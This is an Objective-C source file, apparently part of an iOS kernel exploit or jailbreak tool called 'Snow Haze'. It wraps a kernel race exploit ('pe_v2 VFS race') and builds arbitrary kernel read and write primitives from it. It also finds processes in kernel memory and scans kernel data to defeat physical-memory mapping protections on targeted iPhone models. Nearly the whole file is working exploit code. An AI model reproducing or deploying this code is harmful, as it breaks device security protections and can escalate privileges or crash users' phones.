/*
 * standalone_shim.m — kread/kwrite/phystokv without libjailbreak
 *
 * Uses the early KRW from silentIO.m (gPrimitives.kreadbuf/kwritebuf)
 * and hardcoded offsets from kernel_offsets_26_0.h.
 */

#import <Foundation/Foundation.h>
#include <stdio.h>
#include <stdarg.h>
#include <string.h>
#include <unistd.h>
#include <sys/utsname.h>

#include "standalone_shim.h"
#include "../plugin/kernel_offsets_26_0.h"

/* Globals from silentIO.m */
typedef void (^kernel_map_accessor)(void *ptr);
struct kernel_primitives {
    int (*kreadbuf)(uint64_t kaddr, void *output, size_t size);
    int (*kwritebuf)(uint64_t kaddr, const void *input, size_t size);
    int (*physreadbuf)(uint64_t physaddr, void *output, size_t size);
    int (*physwritebuf)(uint64_t physaddr, const void *input, size_t size);
    unsigned krwMinSafeReadSize;
    uint64_t (*kcall)(uint64_t func, int argc, const uint64_t *argv);
    void (*kexec)(void *state);
    int (*kalloc_global)(uint64_t *addr, uint64_t size);
    int (*kalloc_local)(uint64_t *addr, uint64_t size);
    int (*kfree_global)(uint64_t addr, uint64_t size);
    int (*kmap)(uint64_t pa, uint64_t size, void **uaddr);
    int (*physaccess_mapped)(uint64_t pa, uint64_t size, kernel_map_accessor accessorBlock);
    uint64_t (*vtophys)(uint64_t ttep, uint64_t va);
    uint64_t (*phystokv)(uint64_t pa);
};

struct system_info {
    struct { uint64_t slide; uint64_t staticBase; } kernelConstant;
};

struct kernel_primitives gPrimitives = {0};
struct system_info gSystemInfo = {0};

uint64_t g_physmap_offset = 0;
uint64_t g_kernel_slide_ext = 0;
uint64_t g_kernel_ttep = 0;

/* silentIO.m entry point */
extern int exploit_init(const char *flavor);

/* ---- Logging ---- */

static snow_log_fn g_log_cb = NULL;

void snow_set_log_callback(snow_log_fn fn) { g_log_cb = fn; }

void snow_log(const char *fmt, ...) {
    char buf[1024];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (g_log_cb) g_log_cb(buf);
    NSLog(@"%s", buf);
}

/* ---- Primitives ---- */

uint64_t shim_kread64(uint64_t kva) {
    if (!gPrimitives.kreadbuf) return 0;
    if (kva < 0xffffffc000000000ULL && kva != 0) return 0;
    uint64_t val = 0;
    gPrimitives.kreadbuf(kva, &val, 8);
    return val;
}

void shim_kwrite64(uint64_t kva, uint64_t val) {
    if (!gPrimitives.kwritebuf) return;
    uint8_t tmp[32];
    gPrimitives.kreadbuf(kva, tmp, 32);
    *(uint64_t *)tmp = val;
    gPrimitives.kwritebuf(kva, tmp, 32);
}

uint64_t shim_kread_ptr(uint64_t kva) {
    uint64_t val = shim_kread64(kva);
    if (!val) return 0;
    val |= 0xffffff8000000000ULL;
    return val;
}

uint64_t shim_phystokv(uint64_t pa) {
    if (!g_physmap_offset) return 0;
    return pa + g_physmap_offset;
}

uint64_t shim_proc_find(pid_t pid) {
    uint64_t allproc = shim_kread_ptr(KSYM_ALLPROC + g_kernel_slide_ext);
    if (!allproc) return 0;
    uint64_t proc = allproc;
    for (int i = 0; i < 2048 && proc; i++) {
        int32_t p_pid = (int32_t)(shim_kread64(proc + KOFF_PROC_PID) & 0xFFFFFFFF);
        if (p_pid == pid) return proc;
        uint64_t next = shim_kread64(proc + 0x8);
        if (!next || next < 0xfffffff000000000ULL) break;
        proc = next | 0xffffff8000000000ULL;
    }
    return 0;
}

/* ---- Discover physmap offset ---- */

static int discover_physmap(void) {
    uint64_t kpmap_ptr = shim_kread_ptr(KSYM_KERNEL_PMAP + g_kernel_slide_ext);
    if (!kpmap_ptr) {
        snow_log("[shim] FAIL: kernel_pmap read returned 0");
        return -1;
    }
    snow_log("[shim] kernel_pmap = %llx", (unsigned long long)kpmap_ptr);

    #define PMAP_SCAN_SLOTS 32
    uint64_t vals[PMAP_SCAN_SLOTS];
    snow_log("[shim] pmap struct dump (first 0x100 bytes):");
    for (int i = 0; i < PMAP_SCAN_SLOTS; i++) {
        vals[i] = shim_kread64(kpmap_ptr + (uint64_t)i * 8);
        snow_log("[shim]   +0x%02x = %016llx", i * 8, (unsigned long long)vals[i]);
    }

    /* ---- Strategy 1: tte/ttep KVA-PA pair (pre-SPTM kernels) ---- */
    #define IS_KVA(x)  ((x) >= 0xfffffff000000000ULL)
    #define IS_DRAM_WIDE(x) ((x) >= 0x100000000ULL && (x) < 0x20000000000ULL)

    for (int i = 0; i < PMAP_SCAN_SLOTS; i++) {
        if (!IS_KVA(vals[i])) continue;
        uint64_t tte = vals[i];
        int jmin = (i > 4) ? i - 4 : 0;
        int jmax = (i + 5 < PMAP_SCAN_SLOTS) ? i + 5 : PMAP_SCAN_SLOTS;
        for (int j = jmin; j < jmax; j++) {
            if (j == i) continue;
            if (!IS_DRAM_WIDE(vals[j])) continue;
            uint64_t ttep = vals[j];
            if (tte <= ttep) continue;
            uint64_t offset = tte - ttep;
            if (offset < 0xffffffc000000000ULL) continue;
            snow_log("[shim] PAIR: tte=%llx ttep=%llx offset=%llx",
                     (unsigned long long)tte, (unsigned long long)ttep,
                     (unsigned long long)offset);
            g_physmap_offset = offset;
            g_kernel_ttep = ttep;
            uint64_t verify = shim_kread64(ttep + offset);
            snow_log("[shim] verify: %llx", (unsigned long long)verify);
            return 0;
        }
    }
    snow_log("[shim] no tte/ttep pair — trying SPTM strategy");

    /* ---- Strategy 2: iOS 26 SPTM ----
     * pmap struct no longer contains tte KVA. The page table PA is
     * embedded in a PTE descriptor at +0x00 (bits [1:0]=0b11, PA in [47:12]).
     * We extract ttep, then scan kernel DATA for gVirtBase/gPhysBase
     * to compute physmap_offset. */

    uint64_t pte0 = vals[0];
    if ((pte0 & 3) != 3) {
        snow_log("[shim] FAIL: pmap[+0x00] not a valid PTE (0x%llx)",
                 (unsigned long long)pte0);
        return -1;
    }
    uint64_t ttep_pa = pte0 & 0x0000FFFFFFFFF000ULL;
    g_kernel_ttep = ttep_pa;
    snow_log("[shim] ttep_pa = %llx (from PTE descriptor)", (unsigned long long)ttep_pa);

    /* Determine DRAM base from ttep PA range */
    uint64_t dram_base;
    if (ttep_pa >= 0x10000000000ULL && ttep_pa < 0x10800000000ULL)
        dram_base = 0x10000000000ULL;
    else if (ttep_pa >= 0x800000000ULL && ttep_pa < 0x1000000000ULL)
        dram_base = 0x800000000ULL;
    else
        dram_base = ttep_pa & ~0x3FFFFFFFULL;

    uint64_t ttep_off = ttep_pa - dram_base;
    snow_log("[shim] dram_base = %llx, ttep_off = %llx",
             (unsigned long long)dram_base, (unsigned long long)ttep_off);

    /* Scan ONLY within known-mapped kernel segments for gVirtBase/gPhysBase.
     * The ±1MB approach panicked because it extended into unmapped VA space.
     * KC_DATA_VA through KC_BSS end are confirmed mapped (we read KSYM_KERNEL_PMAP
     * and KSYM_ALLPROC successfully, both within this range). */
    uint64_t safe_lo = KC_DATA_VA + g_kernel_slide_ext;
    uint64_t safe_hi = (KC_BSS_VA + KC_BSS_SIZE + 7) & ~7ULL;
    safe_hi += g_kernel_slide_ext;

    snow_log("[shim] safe scan %llx..%llx (%llu KB) for gVirtBase/gPhysBase",
             (unsigned long long)safe_lo, (unsigned long long)safe_hi,
             (unsigned long long)((safe_hi - safe_lo) / 1024));

    uint64_t best_virt = 0, best_phys = 0;
    int candidates = 0;
    int progress = 0;
    int total = (int)((safe_hi - safe_lo) / 8);

    for (uint64_t a = safe_lo; a < safe_hi; a += 8) {
        progress++;
        if ((progress % 8192) == 0)
            snow_log("[shim] scan progress: %d / %d (%d%%)",
                     progress, total, (int)((uint64_t)progress * 100 / total));

        uint64_t v = shim_kread64(a);

        if (v < 0xFFFFFFE000000000ULL || v > 0xFFFFFFF800000000ULL) continue;
        if ((v & 0xFFF) != 0) continue;

        for (int d = -8; d <= 8; d++) {
            if (d == 0) continue;
            uint64_t na = a + d * 8;
            if (na < safe_lo || na >= safe_hi) continue;
            uint64_t nv = shim_kread64(na);
            if (nv < dram_base || nv >= dram_base + 0x800000000ULL) continue;
            if ((nv & 0xFFFFFFF) != 0) continue;

            uint64_t off = v - nv;
            uint64_t test_kva = ttep_pa + off;
            if (test_kva < 0xFFFFFFE000000000ULL) continue;
            if (test_kva > 0xFFFFFFF800000000ULL) continue;

            snow_log("[shim] candidate #%d: gVirt=%llx gPhys=%llx off=%llx",
                     candidates, (unsigned long long)v,
                     (unsigned long long)nv, (unsigned long long)off);
            snow_log("[shim]   phystokv(ttep) = %llx",
                     (unsigned long long)test_kva);
            candidates++;

            if (!best_virt) {
                best_virt = v;
                best_phys = nv;
            }
        }
    }

    if (!best_virt) {
        snow_log("[shim] FAIL: gVirtBase/gPhysBase not found in DATA/BSS (%d scanned)",
                 progress);
        snow_log("[shim] they may be in __DATA_CONST (outside safe scan range)");
        return -1;
    }

    g_physmap_offset = best_virt - best_phys;
    snow_log("[shim] gVirtBase=%llx gPhysBase=%llx",
             (unsigned long long)best_virt, (unsigned long long)best_phys);
    snow_log("[shim] physmap_offset = %llx", (unsigned long long)g_physmap_offset);

    /* NOTE: skip physmap verification read — on SPTM devices, page table pages
     * (including ttep) are unmapped from the physmap. Reading phystokv(ttep)
     * would cause a data abort / kernel panic. Verification deferred to
     * SPTM probe which uses non-page-table physical addresses. */
    snow_log("[shim] phystokv(ttep) = %llx (not verified — SPTM may block)",
             (unsigned long long)(ttep_pa + g_physmap_offset));

    return 0;

    #undef IS_KVA
    #undef IS_DRAM_WIDE
    #undef PMAP_SCAN_SLOTS
}

/* ---- Device check ---- */

bool snow_check_device(char *out_info, int out_len) {
    struct utsname u = {0};
    uname(&u);
    snprintf(out_info, out_len, "%s / %s", u.machine, u.release);
    bool ok = (strstr(u.machine, "iPhone17,1") != NULL ||
               strstr(u.machine, "iPhone17,2") != NULL);
    snow_log("[check] machine=%s release=%s %s",
             u.machine, u.release, ok ? "OK" : "UNSUPPORTED");
    return ok;
}

/* ---- Exploit wrapper ---- */

static int g_exploit_done = 0;

int snow_run_exploit(void) {
    snow_log("========================================");
    snow_log("Snow Haze — Kernel Exploit");
    snow_log("========================================");

    if (g_exploit_done) {
        snow_log("[exploit] already ran — reboot required to retry");
        return -99;
    }

    snow_log("[exploit] starting pe_v2 VFS race...");
    snow_log("[exploit] if device panics here, reboot and try again");
    snow_log("[exploit] (SPTM may block physmap access during race)");

    int r = exploit_init("default");
    g_exploit_done = 1;
    if (r != 0) {
        snow_log("[exploit] FAILED: %d", r);
        return r;
    }

    g_kernel_slide_ext = gSystemInfo.kernelConstant.slide;
    snow_log("[exploit] kernel_slide = %llx", (unsigned long long)g_kernel_slide_ext);

    r = discover_physmap();
    if (r != 0) {
        snow_log("[exploit] physmap discovery failed: %d", r);
        return r;
    }

    snow_log("[exploit] kernel r/w + physmap ready");
    return 0;
}

/* ---- SPTM probe wrapper ---- */

int snow_run_sptm_probe(void) {
    extern int standalone_sptm_probe(void);
    return standalone_sptm_probe();
}
